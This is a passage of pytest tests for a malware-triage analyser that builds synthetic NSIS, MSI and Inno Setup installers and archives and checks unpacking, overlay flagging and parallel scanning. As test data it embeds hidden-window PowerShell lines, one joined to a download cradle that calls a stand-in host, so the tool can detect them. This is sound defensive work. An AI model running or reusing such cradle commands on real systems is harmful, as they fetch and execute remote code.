    few = analyse(write("a.exe", _importing(3, wanted))).data["pe"]
    many = analyse(write("b.exe", _importing(9000, wanted))).data["pe"]
    assert many["import_count"] == 9004 and few["import_count"] == 7
    assert list(many["imports"]) == ["FIRST.dll", "KERNEL32.dll", "WS2_32.dll"]
    assert many["api_names"] == few["api_names"] and many["api_names"]


def test_every_export_is_counted():
    from types import SimpleNamespace as Some
    addresses = struct.pack("<9I", 1, 2, 0, 4, 5, 6, 0, 8, 9)
    pe = Some(__data__=b"\x00" * 8 + addresses, get_offset_from_rva=lambda rva: rva - 100)
    table = Some(struct=Some(NumberOfFunctions=9, AddressOfFunctions=108))
    assert pe_module._export_count(pe, table, 3) == 7
    assert pe_module._export_count(pe, table, 9) == 9 and pe_module._export_count(pe, None, 0) == 0


@needs_pefile
def test_a_signature_table_that_holds_none_is_not_called_signed(write):
    report = analyse(write("a.exe", build_pe(certificate=b"\x00" * 512)))
    assert "signed   no:" in cli.render_human(report)


def test_a_library_with_a_long_string_table_keeps_its_names(write):
    names = [f"lib{n}.so" for n in range(3)]
    plain = analyse(write("a.so", build_elf(needed=names))).data["elf"]
    assert plain["needed"] == names
    assert DEFAULT_CONFIG["elf_max_string_table_bytes"] >= 1 << 24


# v0.7.40: what a program or an installer has behind it, and several files at once.

from maltriage import msi as msi_module
from maltriage import nsis as nsis_module


def _nsis_bzip2(data):
    """As NSIS writes it: no marks but one byte for each, and no checksums."""
    bits = bin(int.from_bytes(b"\x01" + bz2.compress(data, 1), "big"))[3:]
    block, end = f"{0x314159265359:048b}", f"{0x177245385090:048b}"
    marks = [m.start() for m in re.finditer(f"(?={block}|{end})", bits)]
    out = "".join(f"{0x31:08b}" + bits[a + 81:b] for a, b in zip(marks, marks[1:])) + f"{0x17:08b}"
    out += "0" * (-len(out) % 8)
    return int("1" + out, 2).to_bytes(len(out) // 8 + 1, "big")[1:]


def _nsis_deflate(data):
    """A stored block, which NSIS writes without the check of its length."""
    pieces = [data[at:at + 60000] for at in range(0, len(data), 60000)] or [b""]
    return b"".join(bytes([n == len(pieces)]) + struct.pack("<H", len(p)) + p
                    for n, p in enumerate(pieces, start=1))


def _nsis_lzma(data):
    return b"\x5d\x00\x00\x10\x00" + lzma.compress(data, lzma.FORMAT_RAW, filters=[
        {"id": lzma.FILTER_LZMA1, "dict_size": 1 << 20, "lc": 3, "lp": 0, "pb": 2}])


_NSIS_PACKED = {"lzma": _nsis_lzma, "bzip2": _nsis_bzip2, "deflate, stored": _nsis_deflate,
                "deflate": lambda data: _raw_deflate(data), "filtered lzma": lambda data: b"\x00" + _nsis_lzma(data)}


def _nsis(files, packed="lzma", solid=True, wide=True, names=True, extra=(), big=False, crc=b"sum!"):
    """An NSIS installer's data around `files`, its script naming them."""
    letter = (lambda t: t.encode("utf-16-le")) if wide else (lambda t: t.encode("cp1252"))
    folder = b"\x03\x00\x15\x80" if wide else b"\x03\x95\x80"       # $INSTDIR
    table, steps, at = bytearray(letter("\0")), b"", 0
    pack = _NSIS_PACKED[packed]
    stored = [d if solid else pack(d) for _, d in files]
    for (name, _), body in zip(files, stored):
        where = len(table) // (2 if wide else 1)
        table += folder + letter("\\" + name + "\0")
        steps += struct.pack("<7I", 20 if names else 1, 0, where, at, 0, 0, 0)
        at += 4 + len(body)
    for text in extra:
        table += letter(text + "\0")
    entry, head = (12, "<QI") if big else (8, "<II")
    start = 4 + 8 * entry
    offsets = [start, start, start, start + len(steps), start + len(steps) + len(table)] + [
        start + len(steps) + len(table)] * 3
    script = bytes(4) + b"".join(struct.pack(head, o, len(files) if n == 2 else 0)
                                 for n, o in enumerate(offsets)) + steps + bytes(table)
    if solid:
        body = pack(b"".join(struct.pack("<I", len(d)) + d for d in [script, *stored]))
    else:
        body = b"".join(struct.pack("<I", len(d) | 0x80000000) + d for d in [pack(script), *stored])
    return (struct.pack("<I", 0) + b"\xef\xbe\xad\xdeNullsoftInst"
            + struct.pack("<II", len(script), 28 + len(body) + len(crc)) + body + crc)


_INSTALLED = [("readme.txt", b"read me first. " * 300), ("setup.exe", _HELD), ("last.dat", bytes(range(256)) * 700)]


def _opened(data, stop=lambda: False):
    installer = nsis_module.Installer(bytes_reader(data), 0, len(data))
    return installer, [(name, b"".join(pieces)) for name, _, pieces in installer.files(stop)]


@pytest.mark.parametrize("packed", list(_NSIS_PACKED))
@pytest.mark.parametrize("solid", [True, False])
@pytest.mark.parametrize("wide", [True, False])
def test_the_files_of_an_nsis_installer_are_read_by_name(packed, solid, wide):
    for big in (False, True):
        installer, files = _opened(_nsis(_INSTALLED, packed, solid, wide, big=big,
                                         extra=["https://a.example/b", "powershell -w hidden"]))
        assert files == _INSTALLED
        assert installer.solid is solid
        assert installer.text.splitlines()[-2:] == ["https://a.example/b", "powershell -w hidden"]
    assert [n for n, _ in _opened(_nsis(_INSTALLED, packed, solid, wide, names=False))[1]] == [
        "file 1", "file 2", "file 3"]


@pytest.mark.parametrize("data", [b"a", b"aaaa", b"aaaaa" + b"b" * 300, b"ab" * 70_001, bytes(300_000),
                                  random.Random(70).randbytes(260_000), b"the end\0"])
def test_bzip2_without_its_marks_loses_nothing(data):
    packed = _nsis_bzip2(data)
    assert b"".join(nsis_module._bzip2(bytes_reader(packed), 0, len(packed))) == data


def test_deflate_goes_on_where_zlib_gives_up():
    """The first block is an ordinary one, and the next is stored."""
    first, second = random.Random(76).randbytes(50) * 2000, random.Random(77).randbytes(90_000)
    packer = zlib.compressobj(9, zlib.DEFLATED, -15)
    packed = packer.compress(first) + packer.flush(zlib.Z_SYNC_FLUSH)
    assert packed.endswith(b"\x00\x00\xff\xff")
    packed = packed[:-2] + _nsis_deflate(second)
    assert b"".join(nsis_module._deflate(bytes_reader(packed), 0, len(packed))) == first + second


def test_a_last_byte_that_is_not_found_leaves_the_rest_in_place(monkeypatch):
    monkeypatch.setattr(nsis_module, "_comes_out", lambda block, size: False)
    data = _nsis(_INSTALLED, "bzip2")
    with pytest.raises(nsis_module.Unreadable):         # the script's length is in the first bytes
        monkeypatch.setattr(nsis_module, "_bzip2", lambda *a: iter([b"\x01\x00\x00\x00"]))
        nsis_module.Installer(bytes_reader(data), 0, len(data))
    monkeypatch.undo()
    monkeypatch.setattr(nsis_module, "_comes_out", lambda block, size: False)
    for size in (1, 5, 4000):
        text = random.Random(size).randbytes(size)
        packed = _nsis_bzip2(text)
        out = b"".join(nsis_module._bzip2(bytes_reader(packed), 0, len(packed)))
        assert len(out) == size and out[:-1] == text[:-1]


def test_a_block_that_is_cut_or_is_none_is_said_to_be():
    packed = _nsis_bzip2(random.Random(71).randbytes(20_000))
    for broken in (packed[:9000], b"\x31" + bytes(90), b"\x99" + packed[1:]):
        with pytest.raises((EOFError, ValueError, OSError)):
            list(nsis_module._bzip2(bytes_reader(broken), 0, len(broken)))


def test_an_installers_strings_have_a_mark_for_each_variable():
    wide = "a\3\x8015b\4\1c\2\x8181d\0".encode("utf-16-le")
    assert nsis_module._string(b"x\xfd\x01\x02y\xfc\xfdz\x04\x01!\0", 0, False) == "x$?y\xfdz !"
    assert nsis_module._string("a\3\x80b\4\5c\ue001\x81d\0".encode("utf-16-le"), 0, True) == "a$?b c$?d"
    assert wide


def _behind(kind, files, **kwargs):
    return {
        "nsis": lambda: _STUB + _nsis(files, **kwargs),
        "nsis, each file alone": lambda: _STUB + _nsis(files, solid=False, **kwargs),
        "7z": lambda: _STUB + _build_7z(files),
        "7z after its settings": lambda: _STUB + b";!@Install@!UTF-8!\r\nRunProgram=" + _build_7z(files),
        "zip": lambda: _STUB + _zip_bytes(files),
        "zip after something": lambda: _STUB + b"[Setup]\r\ntitle=x\r\n" + _zip_bytes(files),
        "zip counted from the program": lambda: _zip_after(_STUB, files),
        "zip in a section": lambda: build_pe(imports=DEMO_IMPORTS, sections=[
            (".text", SECTION_CODE, _quiet(0x400)), ("_winzip_", SECTION_DATA, _aligned_zip(files))]),
        "cabinet": lambda: _STUB + build_cab(files),
        "burn": lambda: _burn_program([build_cab([("ui.txt", b"ui")]), build_cab(files)], between=bytes(range(64))),
        "msi": lambda: _msi({"Binary.a": b"no program", "Data.cab": build_cab(files)}),
        "msi, in its own right": lambda: _msi({"Binary." + n: d for n, d in files}),
    }[kind]()


def _zip_after(prefix, files):
    out = io.BytesIO(prefix)
    out.seek(0, 2)
    with zipfile.ZipFile(out, "a", zipfile.ZIP_DEFLATED) as archive:
        for name, data in files:
            archive.writestr(name, data)
    return out.getvalue()


def _aligned_zip(files):
    """One that a section can end with: the rest of it is the comment."""
    data = bytearray(_zip_bytes(files))
    pad = -len(data) % 0x200
    data[-2:] = struct.pack("<H", pad)
    return bytes(data) + bytes(pad)


def _msi_name(text):
    letters, out = msi_module._LETTERS, ""
    while text:
        if len(text) > 1 and text[0] in letters and text[1] in letters:
            out += chr(0x3800 + letters.index(text[0]) + 64 * letters.index(text[1]))
            text = text[2:]
        else:
            out += chr(0x4800 + letters.index(text[0])) if text[0] in letters else text[0]
            text = text[1:]
    return out


def _msi(files, tables=True, clsid=ole_module._MSI_CLSIDS[0]):
    tree = {name if name[0] == "\x05" else _msi_name(name): data for name, data in files.items()}
    if tables:
        tree["\u4840" + _msi_name("_StringData")] = b"a table's strings" * 9
        tree["\x05SummaryInformation"] = b"about it" * 9
    return bytes(_cfb(tree, clsid)[0])


_BEHIND = ["nsis", "nsis, each file alone", "7z", "7z after its settings", "zip", "zip after something",
           "zip counted from the program", "zip in a section", "cabinet", "burn", "msi", "msi, in its own right"]


def _all_reports(report):
    yield report
    for child in report.children:
        yield from _all_reports(child)


@needs_pefile
@pytest.mark.parametrize("kind", _BEHIND)
def test_a_program_that_unpacks_itself_is_judged_by_what_it_unpacks(write, kind):
    report = analyse(write("setup.msi" if "msi" in kind else "setup.exe", _behind(kind, _INSTALLED)))
    there = {r.data["hashes"]["sha256"] for r in _all_reports(report)}
    assert {_sha256_of(d) for _, d in _INSTALLED} <= there
    assert report.severity == "medium"
    held = [r for r in _all_reports(report) if any(f["severity"] == "medium" for f in r.findings)]
    assert held and all(r.path.endswith("setup.exe") and "!/" in r.path for r in held)
    if "msi" not in kind:
        found = next(f for f in report.findings if f["key"] == "self_extracting")
        assert found["severity"] == "low"
        assert not any(key.startswith("_") for key in report.data["archive"])


@pytest.mark.parametrize("kind", _BEHIND)
def test_an_ordinary_installer_is_not_held(write, kind):
    noise = _zip_bytes([("a.bin", random.Random(72).randbytes(150_000))])
    files = [("readme.txt", b"read me first. " * 300), ("lib.dll", _STUB), ("more.zip", noise)]
    report = analyse(write("setup.msi" if "msi" in kind else "setup.exe", _behind(kind, files)))
    assert report.severity in ("info", "low")
    assert _sha256_of(noise) in {r.data["hashes"]["sha256"] for r in _all_reports(report)}


def _zip_with_a_gap(noise):
    data = _zip_bytes([("a.txt", b"hello " * 5000), ("b.txt", b"other " * 5000)])
    second, directory = data.index(b"PK\x03\x04", 4), data.index(b"PK\x01\x02")
    out = bytearray(data[:second] + noise + data[second:])
    entry = out.index(b"PK\x01\x02", directory + len(noise) + 4)
    struct.pack_into("<I", out, entry + 42, second + len(noise))
    struct.pack_into("<I", out, out.rindex(b"PK\x05\x06") + 16, directory + len(noise))
    return bytes(out)


def _zip_with(noise, at, value):
    data = bytearray(_zip_bytes([("a.txt", b"hello " * 5000), ("x.bin", noise)]))
    entry = data.rindex(b"PK\x01\x02")
    struct.pack_into("<H", data, entry + at, value)
    struct.pack_into("<H", data, struct.unpack_from("<I", data, entry + 42)[0] + at - 2, value)
    return bytes(data)


def _7z_with_a_gap(noise):
    data = _build_7z([("a.txt", b"hello " * 5000)])
    offset, size, crc = struct.unpack_from("<QQI", data, 12)
    start = struct.pack("<QQI", offset + len(noise), size, crc)
    return (data[:8] + struct.pack("<I", zlib.crc32(start)) + start
            + data[32:32 + offset] + noise + data[32 + offset:])


_BESIDE = {
    "before a zip": lambda noise: noise + _zip_bytes([("a.txt", _TEXT)]),
    "between two files of a zip": _zip_with_a_gap,
    "encrypted in a zip": lambda noise: _zip_with(noise, 8, 1),
    "under a method nobody has": lambda noise: _zip_with(noise, 10, 97),
    "before a 7z": lambda noise: noise + _build_7z([("a.txt", _TEXT)]),
    "in a 7z, in no stream of it": _7z_with_a_gap,
    "in an encrypted 7z": lambda noise: _build_7z([("a.bin", noise)], encrypted=True),
    "encrypted in a rar 5": lambda noise: _rar5([_rar5_file("a.bin", noise, extra=[(1, bytes(40))])]),
    "encrypted in a rar 4": lambda noise: _rar4([_rar4_file("a.bin", noise, flags=0x8004)]),
    "in a rar, in no file of it": lambda noise: _rar4([_rar4_block(0x78, 0x8000, struct.pack("<I", len(noise))) + noise]),
    "after an installer's data": lambda noise: _nsis([("a.txt", _TEXT)]) + noise,
}


@needs_pefile
@pytest.mark.parametrize("place", list(_BESIDE))
def test_an_archive_accounts_for_its_files_and_nothing_beside_them(write, place):
    """The outline of a ZIP or a 7z used to be enough: random bytes between
    its files were its own."""
    report = analyse(write("a.exe", _STUB + _BESIDE[place](_BLOB)))
    assert _pe_keys(report)["unexplained_overlay"]["severity"] == "medium"


def test_what_is_behind_a_program_and_not_opened_is_said(write):
    # A table that holds around a description that does not.
    report = analyse(write("a.exe", _inno_setup(_BLOB)))
    assert any("Inno Setup" in note for note in report.thin().values())
    assert not any(f["key"] == "self_extracting" for f in report.findings)
    # An installer's outline around what is none.
    report = analyse(write("b.exe", _STUB + _nsis_data(_BLOB)))
    assert any("NSIS" in note for note in report.thin().values())
    # A password on the names too is the archive's to say.
    encrypted = analyse(write("c.exe", _STUB + _build_7z([("a.exe", _HELD)], encrypted=True)))
    assert any(f["key"] == "archive_encrypted" for f in encrypted.findings)


@needs_pefile
def test_a_zip_that_ends_a_program_in_its_resources_is_opened_once(write):
    program = build_pe(imports=DEMO_IMPORTS, resources=[(10, _aligned_zip(_INSTALLED))])
    report = analyse(write("a.exe", program))
    assert len(report.children) == len(_INSTALLED)
    behind = analyse(write("b.exe", _behind("zip counted from the program", _INSTALLED)))
    assert len(behind.children) == len(_INSTALLED)
    assert behind.data["archive"].get("unlisted_members", 0) == 0
    # Nor is what the program has among its own bytes.
    ghost = build_pe(imports=DEMO_IMPORTS, sections=[
        (".text", SECTION_CODE, _quiet(0x400)), (".rdata", SECTION_RDATA,
         _zip_bytes([("ghost.txt", _TEXT)]).split(b"PK\x01\x02")[0] + bytes(64))])
    haunted = analyse(write("c.exe", _zip_after(ghost, _INSTALLED)))
    assert len(haunted.children) == len(_INSTALLED)


@needs_pefile
def test_a_zip_in_another_archives_data_is_that_archives(write):
    inner = _zip_bytes(_INSTALLED)
    for program in (_STUB + _nsis([("a.zip", inner)], packed="deflate, stored", crc=b""),
                    _STUB + build_pyinstaller([("a.zip", "x", inner, False)])):
        report = analyse(write("a.exe", program))
        assert {_sha256_of(d) for _, d in _INSTALLED} <= {
            r.data["hashes"]["sha256"] for r in _all_reports(report)}
        assert not any("/setup.exe" in c.path for c in report.children)


@needs_pefile
@pytest.mark.parametrize("solid", [True, False])
def test_junk_in_an_installer_does_not_use_up_the_budget(write, solid):
    junk = [(f"{n}.txt", b"x" * 3000) for n in range(40)]
    program = _STUB + _nsis(junk + [("setup.exe", _HELD)], solid=solid)
    for limit in ({"archive_max_entries": 16}, {"archive_max_total_bytes": 60_000}):
        report = analyse(write("a.exe", program), config={**DEFAULT_CONFIG, **limit})
        assert report.severity == "medium"
        assert report.data["archive"]["truncated"] is True
        assert report.data["archive"]["unopened_files"] == 0
    few = analyse(write("b.exe", _STUB + _nsis([(f"{n}.exe", b"MZ%d" % n) for n in range(9)], solid=solid)),
                  config={**DEFAULT_CONFIG, "archive_max_entries": 6})
    assert few.data["archive"]["unopened_files"] == 4       # the script took one


def test_an_installers_script_is_read_like_any_text(write):
    line = "powershell -w hidden -c " + _CRADLE
    report = analyse(write("a.exe", _STUB + _nsis([("a.txt", _TEXT)], extra=[line])))
    script = next(c for c in report.children if c.path.endswith("installer script.txt"))
    assert "http://a.example/b" in script.data["strings"]["urls"]


def test_nothing_in_an_installer_can_make_it_read_for_long():
    data = _nsis([("a.txt", bytes(30 << 20)), ("b.txt", b"b")])
    asked = []

    def stop():
        asked.append(1)
        return len(asked) > 3
    installer = nsis_module.Installer(bytes_reader(data), 0, len(data))
    assert [name for name, _, _ in installer.files(stop)] == ["a.txt"]
    huge = bytearray(data)
    struct.pack_into("<I", huge, 29, 0x7FFF0000)       # the dictionary
    with pytest.raises(nsis_module.Unreadable):
        nsis_module.Installer(bytes_reader(bytes(huge)), 0, len(huge))
    long = bytearray(data)
    struct.pack_into("<I", long, 20, 1 << 30)
    with pytest.raises(nsis_module.Unreadable, match="a script of"):
        nsis_module.Installer(bytes_reader(bytes(long)), 0, len(long))


def test_installers_and_packages_survive_anything(write):
    rng = random.Random(73)
    builds = [_nsis(_INSTALLED[:2], packed, solid) for packed in _NSIS_PACKED for solid in (True, False)]
    for data in builds:
        for _ in range(25):
            spoiled = bytearray(data[:rng.randrange(28, len(data))] if rng.random() < .3 else data)
            for _ in range(rng.randrange(1, 6)):
                at = rng.randrange(20, min(len(spoiled), rng.choice((60, 400, 1 << 30))))
                spoiled[at] = rng.randrange(256)
            try:
                _opened(bytes(spoiled))
            except (ValueError, EOFError, OSError, lzma.LZMAError, zlib.error, struct.error):
                pass
    package = _msi({"Binary.a": _HELD, "b": b"small"})
    for number in range(60):
        spoiled = bytearray(package)
        for _ in range(rng.randrange(1, 6)):
            spoiled[rng.randrange(8, len(spoiled)) if rng.random() < .5 else rng.randrange(24, 1100)] = rng.randrange(256)
        report = analyse(write("a.msi", bytes(spoiled)))
        assert not report.is_unfinished


def test_a_packages_streams_are_named_and_only_its_files_are_opened(write):
    assert msi_module.name_of(_msi_name("Binary.WixCA_x9")) == "Binary.WixCA_x9"
    report = analyse(write("a.msi", _msi({"Binary.WixCA": b"x" * 9000, "Icon.a": b"small one"})))
    assert [(c.path.split("!/")[1], c.size_bytes) for c in report.children] == [
        ("Binary.WixCA", 9000), ("Icon.a", 9)] or [
        (c.path.split("!/")[1], c.size_bytes) for c in report.children] == [
        ("Icon.a", 9), ("Binary.WixCA", 9000)]
    assert {_sha256_of(b"x" * 9000), _sha256_of(b"small one")} == {
        c.data["hashes"]["sha256"] for c in report.children}
    assert report.data["archive"]["format"] == "msi"
    # By its tables too, when its class says nothing, and not without either.
    other = analyse(write("b.doc", _msi({"Binary.WixCA": b"x" * 9000}, clsid=bytes(16))))
    assert [c.filename for c in other.children] == ["Binary.WixCA"]
    none = analyse(write("c.doc", _msi({"Binary.WixCA": b"x" * 9000}, clsid=bytes(16), tables=False)))
    assert not none.children


def test_a_package_is_read_from_start_to_end_where_mapping_a_file_rewinds_it(write, monkeypatch):
    """Windows does that, to the handle the rest of the file is read by: an
    MSI's hashes were of its first 32 KiB twice and the rest."""
    real = pipeline_module.mmap.mmap

    def rewinding(fileno, *args, **kwargs):
        os.lseek(fileno, 0, os.SEEK_SET)
        return real(fileno, *args, **kwargs)
    monkeypatch.setattr(pipeline_module.mmap, "mmap", rewinding)
    data = _msi({"Binary.a": random.Random(78).randbytes(300_000)})
    for body in (data, data[:-1000], data[:600]):
        report = analyse(write("a.msi", body))
        assert report.data["hashes"]["sha256"] == _sha256_of(body)
        assert report.data["entropy"]["bytes_scanned"] == len(body)


def test_random_bytes_in_a_package_are_judged_in_the_file_they_are_in(write):
    signed = {"a.txt": b"quiet text. " * 20000, "b.zip": _zip_bytes([("a.bin", random.Random(74).randbytes(60_000))])}
    report = analyse(write("a.msi", _msi(signed)))
    assert [f["severity"] for f in _hotspot(report)] == ["low"]
    # Beside every stream they are the package's own.
    beside = analyse(write("b.msi", _msi(signed) + random.Random(75).randbytes(60_000)))
    assert [f["severity"] for f in _hotspot(beside)] == ["medium"]
    # Its signature is its own, as long as one is.
    for size, severity in ((40_000, "low"), (80_000, "medium")):
        blob = random.Random(size).randbytes(size)
        r = analyse(write("d.msi", _msi({**signed, "a.txt": b"quiet text. " * 90000, "\x05DigitalSignature": blob})))
        assert [f["severity"] for f in _hotspot(r)] == [severity]
        assert len(r.children) == 2
    # And so are they when nothing in it will be opened.
    deep = analyse(write("e.zip", _zip_bytes([("a.msi", _msi(signed))])), config={**DEFAULT_CONFIG, "archive_max_depth": 1})
    assert [f["severity"] for f in _hotspot(deep.children[0])] == ["medium"]
    closed = analyse(write("c.msi", _msi(signed)), config={**DEFAULT_CONFIG, "archive_recursion": False})
    assert [f["severity"] for f in _hotspot(closed)] == ["medium"]


def test_icons_in_a_package_do_not_use_up_the_budget(write):
    icons = {f"Icon.{n:02}": b"\x00\x00\x01\x00" + bytes([n]) * 5000 for n in range(40)}
    report = analyse(write("a.msi", _msi({**icons, "Binary.z": _HELD})),
                     config={**DEFAULT_CONFIG, "archive_max_entries": 16})
    assert _sha256_of(_HELD) in {c.data["hashes"]["sha256"] for c in report.children}


# Several at once.

def _plain(report):
    out = report.to_dict()

    def scrub(node):
        node.pop("analyzed_at", None)
        for child in node.get("children") or []:
            scrub(child)
    scrub(out)
    return out


def _many(tmp_path):
    folder = tmp_path / "many"
    folder.mkdir()
    for name, data in {"a.exe": _STUB, "b.exe": _behind("nsis", _INSTALLED), "c.txt": _TEXT,
                       "d.zip": _zip_bytes(_INSTALLED), "e.js": b"var a = 1;", "f.bin": b""}.items():
        (folder / name).write_bytes(data)
    return folder


def test_several_at_once_say_what_one_after_another_says(tmp_path):
    folder = _many(tmp_path)
    alone, together = (pipeline_module.analyse_directory(folder, jobs=n) for n in (1, 3))
    assert [_plain(r) for r in alone] == [_plain(r) for r in together]
    assert [r.filename for r in together] == ["a.exe", "b.exe", "c.txt", "d.zip", "e.js", "f.bin"]
    items = [("benign", path) for path in sorted(folder.iterdir())]
    one, more = (corpus_module.scan_files(items, per_file=True, jobs=n).to_dict() for n in (1, 2))
    assert one["per_file"] == more["per_file"] and one["keys"] == more["keys"]


def test_the_command_line_takes_a_number_of_jobs(tmp_path, capsys):
    folder = _many(tmp_path)
    codes, texts = [], []
    for jobs in ("1", "2"):
        out = tmp_path / f"{jobs}.jsonl"
        codes.append(cli.main(["scan", str(folder), "-j", jobs, "--envelope", str(out)]))
        texts.append(capsys.readouterr().out)
    assert codes[0] == codes[1]
    assert texts[0] == texts[1]
    with pytest.raises(SystemExit):
        cli.main(["scan", str(folder), "-j", "-1"])
    assert parallel_module.jobs_from(0) >= 1
    assert parallel_module.jobs_from(500) == parallel_module.MOST_JOBS


def test_a_file_that_ends_its_process_costs_only_itself(tmp_path, monkeypatch):
    """A process that is ended breaks its whole pool, and which file did it
    is found by giving them out again."""
    paths = [tmp_path / f"{n:02}.txt" for n in range(12)] + [tmp_path / "bad.zip"] + [
        tmp_path / f"{n:02}.txt" for n in range(20, 32)]
    for path in paths:
        path.write_bytes(b"text")
    broken = parallel_module.BrokenProcessPool
    started = []

    class Pool:
        """One that does the work here, and breaks for good at `bad.zip`,
        with everything given out and not yet taken back."""

        def __init__(self, jobs, *_):
            self.jobs, self.over = jobs, False
            started.append(jobs)

        def submit(self, call, path):
            self.over = self.over or path.endswith("bad.zip")

            class Late:
                def result(late):
                    if self.over:
                        raise broken("ended")
                    return analyse(Path(path))
            return Late()

        def shutdown(self, **_):
            pass

        def __enter__(self):
            return self

        def __exit__(self, *_):
            pass
    monkeypatch.setattr(parallel_module, "ProcessPoolExecutor", Pool)
    waited = []
    monkeypatch.setattr(parallel_module, "_result", lambda future, inner=None: (waited.append(1), future.result())[1])
    reports = list(parallel_module.analysed(paths, jobs=2))
    assert [r.filename for r in reports] == [p.name for p in paths]
    assert [r.filename for r in reports if r.is_unfinished] == ["bad.zip"]
    assert "ended" in reports[12].errors["scan"]
    # Few were done alone: the rest went out again two at a time.
    assert started.count(1) <= 3 and len(started) <= 8
    assert len(waited) >= len(paths)        # each by the wait that hears Ctrl+C


def test_where_processes_cannot_share_work_the_files_are_taken_in_turn(tmp_path, monkeypatch):
    folder = _many(tmp_path)

    def none(*args):
        raise PermissionError(13, "no shared memory")
    monkeypatch.setattr(parallel_module, "ProcessPoolExecutor", none)
    before = set(staging_module._open)
    assert len(pipeline_module.analyse_directory(folder, jobs=2)) == 6
    assert staging_module._open == before


def test_one_file_that_cannot_be_read_does_not_end_the_scan(tmp_path, monkeypatch):
    folder = _many(tmp_path)

    def locked(path, *args, **kwargs):
        if path.name == "c.txt":
            raise PermissionError(13, "in use")
        return analyse(path, *args, **kwargs)
    monkeypatch.setattr(parallel_module, "analyse", locked)
    reports = pipeline_module.analyse_directory(folder)
    assert len(reports) == 6 and [r.filename for r in reports if r.is_unfinished] == ["c.txt"]
    assert "c.txt" not in reports[2].errors["scan"]


# v0.7.41: Inno Setup.

from maltriage import inno as inno_module


def _inno_calls(data, flips=True):
    """The way there: `inno._calls_put_back` is the way back."""
    out = bytearray(data)
    at = 0
    while at < len(data) - 4:
        if data[at] not in (0xE8, 0xE9):
            at += 1
            continue
        if data[at + 4] in (0, 0xFF):
            near = int.from_bytes(data[at + 1:at + 4], "little")
            out[at + 1:at + 4] = (near + at + 5 & 0xFFFFFF).to_bytes(3, "little")
            if flips and near & 0x800000:
                out[at + 4] ^= 0xFF
        at += 5
    return bytes(out)


def _inno_block(data, wide=False, packed=True):
    if packed:
        data = _nsis_lzma(data)
    pieces = b"".join(struct.pack("<I", zlib.crc32(data[at:at + 4096])) + data[at:at + 4096]
                      for at in range(0, len(data), 4096))
    head = struct.pack("<QB" if wide else "<IB", len(pieces), packed)
    return struct.pack("<I", zlib.crc32(head)) + head + pieces


_INNO_PACKED = {
    "lzma": _nsis_lzma, "zlib": zlib.compress, "bzip2": bz2.compress,
    "lzma2": lambda data: b"\x10" + lzma.compress(data, lzma.FORMAT_RAW, filters=[
        {"id": lzma.FILTER_LZMA2, "dict_size": 1 << 20}]),
    "stored": None}


def _inno(files, version="5.5.7", unicode=True, packed="lzma", solid=True, calls=(), encrypted=(),
          away=(), dest="{app}\\", text="powershell -w hidden", engine=None, spoil=None, uninstaller=True,
          same=(), sealed=False, engine_calls=True):
    """An Inno Setup installer of `version` around `files`."""
    number = tuple(int(n) for n in version.split("."))
    wide = number >= (7,)
    offset, digest, flag_bytes = ((8, "sha256", 1) if number >= (6, 5) else (4, "sha256", 1) if number >= (6, 4)
                                  else (4, "sha1", 2) if number >= (5, 3, 9) else (4, "md5", 2))
    bits = (4, 8, 16) if flag_bytes == 1 else (16, 64, 128)
    letter = (lambda t: t.encode("utf-16-le")) if unicode else (lambda t: t.encode("cp1252"))
    string = lambda t: struct.pack("<I", len(letter(t))) + letter(t)
    strings, between, after = (16, 53, 24) if number >= (6, 5) else (10, 20, 19)
    blob = lambda body: b"zlb\x1a" + (_INNO_PACKED[packed](body) if _INNO_PACKED[packed] else body)
    ready = [(_inno_calls(d, number >= (5, 3, 9)) if n in calls else d) for n, (_, d) in enumerate(files)]
    data, rows, entries = b"", b"", string("Installer") + string(text) + string("https://a.example/inno")
    chunk = blob(b"".join(ready)) if solid else b""
    inside = 0
    for n, (name, plain) in enumerate(files):
        if not solid:
            chunk, inside = blob(ready[n]), 0
        flags = bits[0] * (n in calls) | bits[1] * (n in encrypted) | bits[2] * (packed != "stored")
        at = 0 if solid else len(data)
        body = hashlib.new(digest, plain).digest()
        if n in same:
            plain, inside = files[0][1], 0      # the first file's bytes under another name
            body = hashlib.new(digest, plain).digest()
        rows += (struct.pack("<ii", *((1, 1) if n in away else (0, 0))) + at.to_bytes(offset, "little")
                 + struct.pack("<qqq", inside, len(plain), len(chunk) - 4) + body + bytes(16)
                 + flags.to_bytes(flag_bytes, "little"))
        entries += (string("") + string(dest + name) + string("") * (strings - 2) + bytes(between)
                    + struct.pack("<I", n) + bytes(after))
        inside += len(ready[n])
        data = chunk if solid else data + chunk
    if uninstaller:
        entries += string("") * strings + bytes(between) + b"\xff" * 4 + bytes(after)
    entries += string("{group}\\not a file")
    described = f"Inno Setup Setup Data ({version}){' (u)' if unicode and number < (7,) else ''}".encode().ljust(64, b"\0")
    described += (struct.pack("<I", 0) + bytes(49) if number >= (6, 5) else b"")
    if sealed:
        described = described[:-1] + b"\2"
        entries, rows = (random.Random(n).randbytes(9000) for n in (85, 86))
    described += _inno_block(entries, wide, not sealed) + _inno_block(rows, wide, not sealed)
    engine = _STUB if engine is None else engine
    program = _inno_block(_inno_calls(engine) if engine_calls else engine, wide)
    overlay = data + described + program
    if spoil:
        overlay = spoil(bytearray(overlay), len(data))

    def build(start):
        places = (start + len(overlay), start + len(data) + len(described), len(engine), zlib.crc32(engine),
                  start + len(data), start)
        head = b"rDlPtS\xcd\xe6\xd7\x7b\x0b\x2a" + struct.pack("<I", 2 if wide else 1)
        body = struct.pack("<qqIIqqI", *places, 0) if wide else struct.pack("<IIIIII", *places)
        table = head + body + struct.pack("<I", zlib.crc32(head + body))
        return build_pe(imports=DEMO_IMPORTS, overlay=bytes(overlay),
                        resources=[(10, b"another", 7), (10, table, 11111)])
    return build(len(build(0)) - len(overlay))


def _read_inno(program):
    installer = inno_module.Installer(bytes_reader(program), len(program))
    installer.name_files()
    out = []
    for file, content in installer.contents(lambda f: True):
        body = io.BufferedReader(content).read()
        out.append((file.name, body, content.sound))
    return installer, out


_CALLING = b"".join(bytes([op]) + struct.pack("<i", to) + b"\x90" * (n % 7) for n, (op, to) in enumerate(
    (random.Random(n).choice((0xE8, 0xE9)), random.Random(n).randrange(-0xFFFFFF, 0xFFFFFF)) for n in range(20000)))


@pytest.mark.parametrize("version", ["5.2.3", "5.3.9", "5.5.7", "6.0.0", "6.4.0", "6.5.1", "7.0.0"])
@pytest.mark.parametrize("solid", [True, False])
def test_the_files_of_an_inno_setup_installer_are_read_by_name(version, solid):
    files = _INSTALLED + [("calls.dll", _CALLING)]
